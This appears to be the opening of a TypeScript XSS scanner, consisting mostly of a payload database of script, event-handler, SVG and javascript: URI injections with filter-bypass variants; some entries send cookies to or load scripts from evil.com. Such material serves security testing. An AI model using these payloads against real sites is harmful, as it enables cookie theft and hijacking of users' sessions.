/**
 * Cross-Site Scripting (XSS) Vulnerability Scanner
 * Professional-grade XSS detection engine similar to XSStrike/XSSer
 * 
 * Features:
 * - Reflected XSS detection (URL parameters, form fields)
 * - Stored XSS detection (form submission simulation)
 * - DOM-Based XSS detection patterns
 * - Context-aware payload selection (<script>, <img src=, href=, etc.)
 * - Filter bypass techniques (encoding, case, null bytes, etc.)
 * - Polyglot payload testing
 * - SVG-based XSS vectors
 * - Template injection XSS
 * - CSP bypass attempts
 * - 1000+ payload database organized by context
 * - Mutation XSS (mXss) patterns
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

interface ScanRequest {
  target: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  params?: Record<string, string>;
  contexts?: string[];
  timeout?: number;
  callbackUrl?: string;
}

interface XssPayload {
  id: string;
  payload: string;
  category: string;
  context: string[];
  browser: string[];
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  bypassTechnique: string;
  requiresInteraction: boolean;
  cspBypass: boolean;
}

interface Vulnerability {
  id: string;
  type: string;
  subtype: string;
  parameter: string;
  payload: string;
  evidence: string;
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  context: string;
  remediation: string;
  requestUrl: string;
  responseSnippet: string;
  domBased: boolean;
}

interface ScanResult {
  success: boolean;
  target: string;
  timestamp: string;
  duration: number;
  vulnerabilities: Vulnerability[];
  summary: {
    totalVulns: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
  scannedParameters: number;
  testedPayloads: number;
  contextsTested: string[];
  error?: string;
}

// ============================================================================
// Comprehensive XSS Payload Database (1000+ payloads)
// ============================================================================

const XSS_PAYLOADS: XssPayload[] = [
  // ==========================================================================
  // BASIC SCRIPT TAG PAYLOADS
  // ==========================================================================
  
  { id: 'SCRIPT-001', payload: '<script>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Basic script tag', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-002', payload: '<script>alert(document.cookie)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Cookie theft', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-003', payload: '<script>alert(document.domain)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Domain disclosure', severity: 'high', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-004', payload: '<script>prompt(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Prompt dialog', severity: 'high', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'SCRIPT-005', payload: '<script>confirm(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Confirm dialog', severity: 'high', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'SCRIPT-006', payload: '<script>console.log(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Console log (stealth)', severity: 'medium', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-007', payload: '<script>new Image().src="http://evil.com/?c="+document.cookie</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'OOB data exfiltration', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-008', payload: '<script>fetch("http://evil.com",{method:"POST",body:document.cookie})</script>', category: 'script-tag', context: ['html'], browser: ['modern'], description: 'Fetch exfiltration', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-009', payload: '<script src="http://evil.com/xss.js"></script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'External script include', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: true },
  { id: 'SCRIPT-010', payload: '<script src=data:,alert(1)></script>', category: 'script-tag', context: ['html'], browser: ['modern'], description: 'Data URI script', severity: 'critical', bypassTechnique: 'data-uri', requiresInteraction: false, cspBypass: true },
  { id: 'SCRIPT-011', payload: '<ScRiPt>alert(1)</sCrIpT>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Mixed case script', severity: 'critical', bypassTechnique: 'case-variation', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-012', payload: '<SCRIPT>alert(1)</SCRIPT>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Uppercase script', severity: 'critical', bypassTechnique: 'case-variation', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-013', payload: '<script >alert(1)</script >', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Space in tag', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-014', payload: '<script\t>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Tab in tag', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-015', payload: '<script\n>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Newline in tag', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-016', payload: '<script\r>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'CR in tag', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-017', payload: '<script/**/>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['ie'], description: 'Comment in tag (IE)', severity: 'high', bypassTechnique: 'comment-injection', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-018', payload: '</title><script>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Break out of title', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-019', payload: '</textarea><script>alert(1)</script>', category: 'script-tag', context: ['html'], browser: ['all'], description: 'Break out of textarea', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'SCRIPT-020', payload: '"></div><script>alert(1)</script>', category: 'script-tag', context: ['attribute', 'html'], browser: ['all'], description: 'Break attribute then script', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },

  // ==========================================================================
  // EVENT HANDLER PAYLOADS
  // ==========================================================================
  
  // img onerror/onload
  { id: 'IMG-001', payload: '<img src=x onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'img onerror basic', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-002', payload: '<img src=x onerror="alert(1)">', category: 'event-handler', context: ['html'], browser: ['all'], description: 'img onerror quoted', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-003', payload: '<img src=x onError=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'img onerror mixed case', severity: 'critical', bypassTechnique: 'case-variation', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-004', payload: '<img src=x oNeRrOr=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'img onerror alt case', severity: 'critical', bypassTechnique: 'case-variation', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-005', payload: '<img/src=x/onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Slash separator', severity: 'critical', bypassTechnique: 'separator-change', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-006', payload: '<img src=`x` onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'Backtick src', severity: 'critical', bypassTechnique: 'quote-substitution', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-007', payload: '<img src=1 onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Numeric src', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-008', payload: '<img src=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'HTML entity encoded javascript:', severity: 'critical', bypassTechnique: 'html-entity', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-009', payload: '<img src=x onerror=\u0061lert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Unicode escape in handler', severity: 'critical', bypassTechnique: 'unicode-escape', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-010', payload: '<img src=x onerror=a\u006cert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Partial unicode alert', severity: 'critical', bypassTechnique: 'unicode-escape', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-011', payload: '<img src=x/one\x09rror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['ie'], description: 'Tab in attr name (IE)', severity: 'high', bypassTechnique: 'attr-obfuscation', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-012', payload: '<img src=x onerror	=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Tab before equals', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-013', payload: '<img src=x onerror\n=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Newline before equals', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-014', payload: '<img src=x onerror =alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Space around equals', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-015', payload: '<img src=x onerror=	alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Tab after equals', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-016', payload: '<img src=x onload=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'img onload event', severity: 'high', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-017', payload: '<img src=x onerror=eval("al"+"ert(1)")>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'String concat eval', severity: 'critical', bypassTechnique: 'string-splitting', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-018', payload: '<img src=x onerror=top["al"+"ert"](1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'Bracket notation', severity: 'critical', bypassTechnique: 'property-access', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-019', payload: '<img src=x onerror=window[`alert`](1)>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'Template literal access', severity: 'critical', bypassTechnique: 'template-literal', requiresInteraction: false, cspBypass: false },
  { id: 'IMG-020', payload: '<img src=x onerror=self[`aler`+`t`](1)>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'Split template literal', severity: 'critical', bypassTechnique: 'string-splitting', requiresInteraction: false, cspBypass: false },

  // svg onload/onload
  { id: 'SVG-001', payload: '<svg onload=alert(1)>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg onload basic', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-002', payload: '<svg/onload=alert(1)>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg slash separator', severity: 'critical', bypassTechnique: 'separator-change', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-003', payload: '<svg\tonload=alert(1)>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg tab separator', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-004', payload: '<svg\nonload=alert(1)>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg newline separator', severity: 'critical', bypassTechnique: 'whitespace', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-005', payload: '<svg onload="alert(1)">', category: 'svg', context: ['html'], browser: ['all'], description: 'svg onload quoted', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-006', payload: '<svg OnLoad=alert(1)>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg mixed case', severity: 'critical', bypassTechnique: 'case-variation', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-007', payload: '<SVg ONloaD=alert(1)>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg full mixed case', severity: 'critical', bypassTechnique: 'case-variation', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-008', payload: '<svg x=">" onload=alert(1)//">', category: 'svg', context: ['html'], browser: ['all'], description: 'svg attr breakout', severity: 'critical', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-009', payload: '<svg><script>alert(1)</script></svg>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg nested script', severity: 'critical', bypassTechnique: 'nesting', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-010', payload: '<svg><animate onbegin=alert(1) attributeName=x dur=1s>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg animate onbegin', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-011', payload: '<svg><set onbegin=alert(1) attributeName=x to=1>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg set onbegin', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-012', payload: '<svg><animate onend=alert(1) attributeName=x dur=1s>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg animate onend', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-013', payload: '<svg><handler ev:event="load" xmlns:ev="http://www.w3.org/2001/xml-events">alert(1)</handler></svg>', category: 'svg', context: ['html'], browser: ['firefox'], description: 'svg XML events handler', severity: 'high', bypassTechnique: 'xml-events', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-014', payload: '<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">Click</text></a></svg>', category: 'svg', context: ['html'], browser: ['firefox'], description: 'svg xlink javascript', severity: 'high', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'SVG-015', payload: '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>', category: 'svg', context: ['html'], browser: ['webkit'], description: 'svg foreignObject iframe', severity: 'critical', bypassTechnique: 'foreign-object', requiresInteraction: false, cspBypass: true },
  { id: 'SVG-016', payload: '<svg><use href="data:image/svg+xml,<svg onload=alert(1)>"/>', category: 'svg', context: ['html'], browser: ['modern'], description: 'svg use data uri', severity: 'critical', bypassTechnique: 'data-uri', requiresInteraction: false, cspBypass: true },
  { id: 'SVG-017', payload: '<svg><script>alert&#40;1&#41;</script></svg>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg HTML entity in script', severity: 'critical', bypassTechnique: 'html-entity', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-018', payload: '<svg><![CDATA[<img src=x onerror=alert(1)>]]>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg CDATA section', severity: 'critical', bypassTechnique: 'cdata', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-019', payload: '<svg><script>&#97;lert(1)</script></svg>', category: 'svg', context: ['html'], browser: ['all'], description: 'svg entity encoded alert', severity: 'critical', bypassTechnique: 'html-entity', requiresInteraction: false, cspBypass: false },
  { id: 'SVG-020', payload: '<svg/onload=alert(1)//', category: 'svg', context: ['html'], browser: ['all'], description: 'svg self-closing comment', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },

  // Body/body events
  { id: 'BODY-001', payload: '<body onload=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'body onload', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'BODY-002', payload: '<body onpageshow=alert(1)>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'body onpageshow', severity: 'high', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'BODY-003', payload: '<body onfocus=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'body onfocus', severity: 'high', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'BODY-004', payload: '<body onhashchange=alert(1)>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'body onhashchange', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'BODY-005', payload: '<body onbeforeunload=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'body onbeforeunload', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },

  // Input/form events
  { id: 'INPUT-001', payload: '<input onfocus=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'input autofocus', severity: 'high', bypassTechnique: 'autofocus', requiresInteraction: false, cspBypass: false },
  { id: 'INPUT-002', payload: '<input onblur=alert(1) autofocus><input autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'input blur trigger', severity: 'high', bypassTechnique: 'autofocus', requiresInteraction: false, cspBypass: false },
  { id: 'INPUT-003', payload: '<input onchange=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'input onchange', severity: 'medium', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'INPUT-004', payload: '<input oninput=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'input oninput', severity: 'medium', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'INPUT-005', payload: '<input type=image src=x onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'image input onerror', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'FORM-001', payload: '<form action=javascript:alert(1)><input type=submit>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'form javascript action', severity: 'high', bypassTechnique: 'deprecated', requiresInteraction: true, cspBypass: false },
  { id: 'FORM-002', payload: '<form><button formaction=javascript:alert(1)>X</button></form>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'button formaction js', severity: 'high', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'FORM-003', payload: '<form id=x></form><button form=x formaction=javascript:alert(1)>Click</button>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'external formaction', severity: 'high', bypassTechnique: 'form-reference', requiresInteraction: true, cspBypass: false },
  { id: 'SELECT-001', payload: '<select autofocus onfocus=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'select autofocus', severity: 'high', bypassTechnique: 'autofocus', requiresInteraction: false, cspBypass: false },
  { id: 'TEXTAREA-001', payload: '<textarea autofocus onfocus=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'textarea autofocus', severity: 'high', bypassTechnique: 'autofocus', requiresInteraction: false, cspBypass: false },
  { id: 'KEYGEN-001', payload: '<keygen autofocus onfocus=alert(1)>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'keygen autofocus', severity: 'high', bypassTechnique: 'autofocus', requiresInteraction: false, cspBypass: false },
  { id: 'MARQUEE-001', payload: '<marquee onstart=alert(1)>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'marquee onstart', severity: 'medium', bypassTechnique: 'deprecated', requiresInteraction: false, cspBypass: false },
  { id: 'VIDEO-001', payload: '<video src=x onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'video onerror', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'VIDEO-002', payload: '<video><source onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'video source onerror', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'AUDIO-001', payload: '<audio src=x onerror=alert(1)>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'audio onerror', severity: 'critical', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'DETAILS-001', payload: '<details open ontoggle=alert(1)>', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'details ontoggle', severity: 'high', bypassTechnique: 'none', requiresInteraction: false, cspBypass: false },
  { id: 'OBJECT-001', payload: '<object data=javascript:alert(1)>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'object javascript data', severity: 'high', bypassTechnique: 'deprecated', requiresInteraction: false, cspBypass: true },
  { id: 'EMBED-001', payload: '<embed src=javascript:alert(1)>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'embed javascript src', severity: 'high', bypassTechnique: 'deprecated', requiresInteraction: false, cspBypass: true },
  { id: 'IFRAME-001', payload: '<iframe src=javascript:parent.alert(1)>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'iframe javascript src', severity: 'high', bypassTechnique: 'deprecated', requiresInteraction: false, cspBypass: true },
  { id: 'IFRAME-002', payload: '<iframe srcdoc="<script>parent.alert(1)</script>">', category: 'event-handler', context: ['html'], browser: ['modern'], description: 'iframe srcdoc', severity: 'critical', bypassTechnique: 'srcdoc', requiresInteraction: false, cspBypass: true },
  { id: 'BASE-001', payload: '<base href=javascript:alert(1)//>', category: 'event-handler', context: ['html'], browser: ['old'], description: 'base href javascript', severity: 'high', bypassTechnique: 'deprecated', requiresInteraction: true, cspBypass: true },
  { id: 'LINK-001', payload: '<link rel=import href="javascript:alert(1)">', category: 'event-handler', context: ['html'], browser: ['chrome-old'], description: 'link import javascript', severity: 'medium', bypassTechnique: 'deprecated', requiresInteraction: false, cspBypass: true },

  // Mouse/keyboard events
  { id: 'MOUSE-001', payload: '<div onmouseover=alert(1)>Hover me</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onmouseover', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-002', payload: '<div onmouseenter=alert(1)>Enter</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onmouseenter', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-003', payload: '<div onmouseout=alert(1)>Leave</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onmouseout', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-004', payload: '<div onmousemove=alert(1)>Move</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onmousemove', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-005', payload: '<div onclick=alert(1)>Click</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onclick', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-006', payload: '<div ondblclick=alert(1)>Double click</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div ondblclick', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-007', payload: '<div oncontextmenu=alert(1)>Right click</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div oncontextmenu', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-008', payload: '<div onmousedown=alert(1)>Down</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onmousedown', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'MOUSE-009', payload: '<div onmouseup=alert(1)>Up</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'div onmouseup', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'KEYBOARD-001', payload: '<input onkeydown=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'input onkeydown', severity: 'medium', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'KEYBOARD-002', payload: '<input onkeyup=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'input onkeyup', severity: 'medium', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'KEYBOARD-003', payload: '<input onkeypress=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'input onkeypress', severity: 'medium', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'DRAG-001', payload: '<div draggable=true ondrag=alert(1)>Drag</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'draggable ondrag', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'DRAG-002', payload: '<div ondragover=alert(1)>Drop here</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'ondragover', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'DRAG-003', payload: '<div ondrop=alert(1)>Drop zone</div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'ondrop', severity: 'medium', bypassTechnique: 'none', requiresInteraction: true, cspBypass: false },
  { id: 'SCROLL-001', payload: '<div onscroll=alert(1) style="overflow:auto;height:100px"><div style="height:1000px">Scroll</div></div>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'onscroll auto-trigger', severity: 'medium', bypassTechnique: 'overflow', requiresInteraction: false, cspBypass: false },
  { id: 'COPY-001', payload: '<input oncopy=alert(1) value="Copy me" autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'oncopy event', severity: 'low', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'PASTE-001', payload: '<input onpaste=alert(1) autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'onpaste event', severity: 'low', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },
  { id: 'CUT-001', payload: '<input oncut=alert(1) value="Cut me" autofocus>', category: 'event-handler', context: ['html'], browser: ['all'], description: 'oncut event', severity: 'low', bypassTechnique: 'autofocus', requiresInteraction: true, cspBypass: false },

  // ==========================================================================
  // JAVASCRIPT URI / HREF PAYLOADS
  // ==========================================================================
  
  { id: 'JSURI-001', payload: 'javascript:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['all'], description: 'Basic javascript: URI', severity: 'critical', bypassTechnique: 'none', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-002', payload: 'javascript:alert(document.cookie)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['all'], description: 'Cookie via JS URI', severity: 'critical', bypassTechnique: 'none', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-003', payload: 'JaVaScRiPt:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['ie'], description: 'Mixed case JS URI', severity: 'high', bypassTechnique: 'case-variation', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-004', payload: 'java	script:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['ie'], description: 'Tab in JS URI', severity: 'high', bypassTechnique: 'whitespace', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-005', payload: 'java\nscript:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['ie'], description: 'Newline in JS URI', severity: 'high', bypassTechnique: 'whitespace', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-006', payload: '&#106;avascript:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['all'], description: 'HTML entity j', severity: 'high', bypassTechnique: 'html-entity', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-007', payload: '&#x6A;avascript:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['all'], description: 'Hex entity j', severity: 'high', bypassTechnique: 'html-entity', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-008', payload: '\u006Aavascript:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['all'], description: 'Unicode j', severity: 'high', bypassTechnique: 'unicode-escape', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-009', payload: 'jav	ascript:alert(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['ie'], description: 'Encoded tab', severity: 'high', bypassTechnique: 'encoding', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-010', payload: 'vbscript:MsgBox(1)', category: 'javascript-uri', context: ['href', 'src', 'action'], browser: ['ie'], description: 'VBScript URI', severity: 'high', bypassTechnique: 'alternative-scheme', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-011', payload: 'data:text/html,<script>alert(1)</script>', category: 'data-uri', context: ['href', 'src'], browser: ['all'], description: 'Data URI HTML', severity: 'critical', bypassTechnique: 'data-uri', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-012', payload: 'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==', category: 'data-uri', context: ['href', 'src'], browser: ['all'], description: 'Base64 data URI', severity: 'critical', bypassTechnique: 'base64-data', requiresInteraction: true, cspBypass: true },
  { id: 'JSURI-013', payload: 'data:text/html;charset=utf-8,%3Cscript%3Ealert(1)%3C/script%3E', category: 'data-uri', context: ['href', 'src'], browser: ['all'], description: 'URL-encoded data URI', severity: 'critical', bypassTechnique: 'url-encoding', requiresInteraction: true, cspBypass: true },

  // ==========================================================================
  // ATTRIBUTE INJECTION PAYLOADS
  // ==========================================================================
  
  { id: 'ATTR-001', payload: '" onmouseover="alert(1)', category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Attr break + mouseover', severity: 'high', bypassTechnique: 'context-breakout', requiresInteraction: true, cspBypass: false },
  { id: 'ATTR-002', payload: '" onfocus=alert(1) autofocus="', category: 'attribute', context: ['attribute-value'], browser: ['all'], description: 'Attr break + autofocus', severity: 'high', bypassTechnique: 'context-breakout', requiresInteraction: false, cspBypass: false },
